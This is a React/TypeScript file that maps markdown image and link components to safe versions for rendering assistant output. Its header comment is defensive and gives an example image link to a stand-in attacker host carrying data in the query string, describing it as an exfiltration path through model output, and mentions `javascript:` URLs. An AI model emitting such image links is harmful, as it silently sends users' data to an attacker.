import type {Components} from "react-markdown";
import {SafeImage, SafeLink} from "./SafeMarkdownParts.tsx";

/**
 * ak-551j (P1): markdown from the assistant (and the Wealth Digest narrative)
 * is model output, so it can carry `![x](https://attacker/?d=<data>)`. A
 * rendered <img> fires that GET the moment the message shows — no click —
 * which is a data-exfiltration path. Images are therefore NEVER rendered:
 * an image becomes a plain, non-fetching link the user can choose to open
 * (http/https only; anything else is just its alt text).
 *
 * Links open in a new tab with noopener/noreferrer/nofollow so following
 * one never leaks the app URL or replaces the app (and the chat stream).
 * ak-umgl: an empty href (what the urlTransform leaves of `javascript:`)
 * renders as plain text; in-page "#…" anchors stay in the page; an image
 * inside a link is a plain label, so links are never nested.
 * (Components: SafeMarkdownParts.tsx; pure rules: safeMarkdownRules.ts.)
 *
 * Raw HTML stays off (no rehype-raw anywhere), so an `<img>` tag in the
 * text renders as text and can't bypass this. react-markdown's default
 * urlTransform still strips `javascript:` and similar URLs.
 */

/** Components map shared by every markdown surface that shows model output. */
export const SAFE_MARKDOWN_COMPONENTS: Components = {
    // Never render <img>: no request leaves the browser until the user clicks.
    img: SafeImage,
    a: SafeLink,
};
